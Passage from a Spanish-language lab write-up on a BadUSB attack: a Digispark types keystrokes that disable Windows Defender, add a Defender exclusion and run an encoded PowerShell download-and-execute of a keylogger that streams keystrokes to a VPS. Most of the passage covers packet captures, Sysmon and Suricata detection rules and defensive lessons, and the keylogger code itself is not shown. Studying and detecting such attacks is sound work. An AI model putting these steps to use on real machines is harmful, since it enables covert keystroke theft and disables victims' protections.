# TcpTestSucceeded : True
```

<figure><img src="../.gitbook/assets/practica-2-34.jpeg" alt=""><figcaption>Ilustración 27 - Testeo de puerto abierto</figcaption></figure>

#### 2. Añadimos una exclusión de Defender (opcional, si el sketch ya lo desactiva):

```text
Add-MpPreference -ExclusionPath "$env:USERPROFILE\Desktop\noMirarAqui"
```

3. Aseguramos que el layout es español (indicador ESP en la barra de tareas).

4. Cerramos las ventanas abiertas para que el Digispark no interfiera.

#### 10.5. Enchufar el Digispark

1. Enchufamos el Digispark en un puerto USB de datos (no en un hub alimentado).

2. No tocamos nada durante 30-40 segundos.

3. El Digispark hará, en orden:

o Abrir Configuración → Seguridad.

o Desactivar Defender.

o Cerrar la ventana.

o Abrir cmd.

o Teclear el comando de PowerShell.

o Pulsar Enter.

o Esperar 15 s.

o Salir.

#### 10.6. Verificar la ejecución

En la VM Windows:

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 48</figcaption></figure>

```powershell
Get-ChildItem "$env:USERPROFILE\Desktop\noMirarAqui" -Force
# Debe contener cliente.exe, cliente.log, ...
Get-Process cliente -ErrorAction SilentlyContinue
```

<figure><img src="../.gitbook/assets/practica-2-35.png" alt=""><figcaption>Ilustración 28 - Prueba de proceso de keylogger</figcaption></figure>

En el VPS (terminal con server.py):

<figure><img src="../.gitbook/assets/practica-2-06.png" alt=""><figcaption>Ilustración 50</figcaption></figure>

```text
2026-XX-XX XX:XX:XX | INFO | Conn-<ip>:<puerto> | Cliente conectado:
<ip>:<puerto>
[14:22:31] hola mundo
[14:22:48] esto es una prueba
```

Cada línea corresponde a una ráfaga de teclas tecleada en la VM Windows.

### VERIFICACIÓN DE LA CONEXIÓN TCP CON WIRESHARK

Para observar a bajo nivel qué ocurre en la conexión entre el cliente y el VPS, podemos capturar el tráfico.

#### 11.1. Capturar el tráfico del keylogger

En el VPS:

```bash
sudo tcpdump -i any -n -w keylogger.pcap 'tcp port 5782'
```

Dejamos la captura en marcha mientras se teclea en la VM Windows. Paramos con Ctrl+C.

#### 11.2. Analizar el .pcap en Wireshark

Abrimos el archivo en Wireshark:

```text
wireshark keylogger.pcap
```

<figure><img src="../.gitbook/assets/practica-2-36.jpeg" alt=""><figcaption>Ilustración 29 - Captura de wireshark</figcaption></figure>

#### 11.3. Filtros útiles

| Filtro | Qué muestra |
| --- | --- |
| tcp.port == 5782 | Todo el tráfico del puerto. |
| tcp.flags.syn == 1 | Handshake (SYN y SYN-ACK). |
| tcp.flags.fin == 1 | Cierre de conexión. |
| tcp.len > 0 | Solo paquetes con payload (sin ACKs vacíos). |
| tcp.flags.reset == 1 | Resets (conexiones cerradas abruptamente). |
| tcp.stream eq 0 | Una conexión concreta. |

*Tabla 6 - Filtros útiles*

<figure><img src="../.gitbook/assets/practica-2-37.png" alt=""><figcaption>Ilustración 30 - Wireshark Three-Way Handshake</figcaption></figure>

<figure><img src="../.gitbook/assets/practica-2-38.png" alt=""><figcaption>Ilustración 31 - Paquetes de payloads</figcaption></figure>

#### 11.4. Secuencia esperada

Al conectar el cliente, veremos:

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 54</figcaption></figure>

```text
1. Cliente → VPS:  [SYN]      Seq=0
2. VPS → Cliente:  [SYN, ACK] Seq=0, Ack=1
3. Cliente → VPS:  [ACK]      Seq=1, Ack=1
```

Al teclear en la VM Windows, por cada línea NDJSON:

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 55</figcaption></figure>

```text
4. Cliente → VPS:  [PSH, ACK] Seq=1, Ack=1, Len=42
{"kind":"press","value":"h",...}\n
5. VPS → Cliente:  [ACK]      Seq=1, Ack=43
```

Al terminar:

<figure><img src="../.gitbook/assets/practica-2-07.png" alt=""><figcaption>Ilustración 56</figcaption></figure>

```text
6. Cliente → VPS:  [FIN, ACK] Seq=43, Ack=1
7. VPS → Cliente:  [FIN, ACK] Seq=1,  Ack=44
8. Cliente → VPS:  [ACK]      Seq=44, Ack=2
```

#### 11.5. Análisis didáctico

- El three-way handshake aparece tal cual: SYN, SYN-ACK, ACK.
- Cada evento NDJSON es un paquete [PSH, ACK] con payload en claro.
- El VPS confirma cada payload con un ACK sin datos.
- El cierre es FIN-ACK, FIN-ACK, ACK (four-way termination).

Este análisis es fundamental para entender la detección defensiva: el tráfico del keylogger tiene una firma muy reconocible (conexión persistente, paquetes pequeños, payload JSON en claro).

#### 11.6. Ejercicio complementario: three-way handshake con nc

Para afianzar el concepto, podemos hacer un ejercicio previo con nc:

Terminal 1 (Wireshark):

```bash
sudo wireshark -i lo -f "tcp port 5555" -k
```

Terminal 2 (servidor):

```text
nc -l -p 5555   # notese: -p obligatorio en netcat-traditional
```

Terminal 3 (cliente):

```text
nc 127.0.0.1 5555
```

Al conectar, Wireshark muestra el handshake completo. Al escribir algo, aparece un [PSH, ACK] con el texto. Al cerrar con Ctrl+C, aparece el FIN-ACK.

Este ejercicio ayuda a visualizar el mismo mecanismo que usa el keylogger, pero con una herramienta interactiva.

<figure><img src="../.gitbook/assets/practica-2-39.png" alt=""><figcaption>Ilustración 32 - Ejemplo de Three-Way Handshake</figcaption></figure>

### ANÁLISIS DEFENSIVO: CÓMO SE DETECTA

Uno de los objetivos centrales de esta práctica es entender cómo se detecta este ataque desde el lado defensivo. Cada paso deja rastro.

#### 12.1. En el endpoint (Sysmon + Defender)

Con Sysmon instalado en la VM Windows (eventos básicos), se registran:

| Event ID | Descripción | Se dispara por powershell.exe -Command "iex (...)" con el Base64 en CommandLine. |
| --- | --- | --- |
| 1 | ProcessCreate | cliente.exe con ParentImage = cmd.exe. |
| 3 | NetworkConnect | cliente.exe conectando a <IP_PUBLIC>:5782. |
| 3 | NetworkConnect | powershell.exe conectando a drive.google.com:443. |
| 11 | FileCreate RegistryEvent (SetValue) | cliente.exe creado en Desktop\noMirarAqui\. |

*Tabla 7 - Detección de keylogger*

Windows Defender:

- Marca cliente.exe como sospechoso (heurística).
- Registra la desactivación de la protección en tiempo real en el log de eventos.

Patrones clave para detección:

- Uso de -EncodedCommand con Base64 → señal clásica de PowerShell malicioso.
- Descarga y ejecución desde Google Drive → patrón habitual de malware evasivo.
- Ejecutable en Desktop con hook de teclado → comportamiento anómalo.
- Conexión persistente a un único destino con payload NDJSON → exfiltración.

#### 12.2. En la red

Con un IDS (Suricata, Zeek) o simplemente con captura, detectamos:

Firma de tráfico NDJSON en claro:

<figure><img src="../.gitbook/assets/practica-2-11.png" alt=""><figcaption>Tabla 8 - Registro de prompts de IA</figcaption></figure>

```text
alert tcp any any -> any 5782 (msg:"Posible keylogger - NDJSON en claro";
\
  flow:to_server,established; \
  content:"\"kind\":\"press\""; nocase; \
  sid:1000001; rev:1;)
```

Patrón de tráfico:

- Conexiones persistentes a un único destino.
- Paquetes pequeños (40-60 bytes) con frecuencia irregular (humana).
- Payload textual con estructura JSON repetitiva.

Zeek (conn.log):

- Conexiones duraderas al mismo destino.
- Volumen de bytes muy bajo en comparación con la duración.
- Sin cifrado → payload legible.

#### 12.3. Lecciones defensivas

1. Defender y UAC son barreras reales: la desactivación de Defender es detectable y debería alertar.

2. El layout del teclado como vector: los Rubber Ducky dependen del layout para funcionar. Esto es una firma.

3. -EncodedCommand con Base64 debe tratarse con sospecha.

4. Descarga desde Internet + ejecución es un patrón que un EDR moderno bloquea por defecto.

5. El nombre del proceso es irrelevante: cliente.exe no dice nada. La detección se basa en comportamiento.

6. El tráfico sin cifrar es trivialmente detectable: TLS + token reducirían mucho la detectabilidad por contenido (aunque no por comportamiento en el endpoint).

## Conclusiones

Al llegar al final de la práctica, la sensación que nos queda es que construir un ataque de este tipo es mucho más artesanal de lo que parece. Cada pieza —el keylogger, el servidor que recoge las teclas, la ofuscación del payload y el propio Digispark— existe por una razón concreta, y comprender esa razón ha sido lo más enriquecedor de todo el proceso. Nos ha permitido ver, lentamente y sin humo, cómo se arma un ataque de ingeniería social por hardware y cómo la víctima puede no tener la más mínima referencia de lo que está pasando.

Las mayores dificultades nos las encontramos en los pequeños detalles. Mapear tecla a tecla el comando para que el layout americano del Digispark funcionara sobre el teclado español de la víctima nos llevó más tiempo del previsto, y codificar el payload en Base64 sobre UTF-16LE, con la exigencia de que el archivo no tuviera salto de línea final, nos hizo repetir la codificación más de una vez; precisamente por eso acabamos entendiendo bien por qué fallaban esas cosas.

En lo didáctico, lo más satisfactorio fue observar la mecánica de la conexión en Wireshark: el threeway handshake estableciendo el canal, los paquetes PSH-ACK transportando cada carácter y el FINACK cerrándola, tal y como prometía la teoría. El análisis defensivo también nos dejó claro qué señales delatan al atacante: la desactivación de Defender, un ejecutable sin firma que se conecta de forma persistente a un único destino o un payload codificado que viaja en claro.

Como mejoras para el futuro, nos queda pendiente cifrar el canal con TLS para complicar el análisis de red, firmar el ejecutable para reducir los falsos positivos de los antivirus y profundizar en la detección con herramientas IDS como Suricata o Zeek. En definitiva, creemos que la práctica cubrió por completo su objetivo: montamos el ataque de principio a fin, entendimos dónde deja rastro cada paso y, sobre todo, aprendimos qué mirar para detectarlo a tiempo.
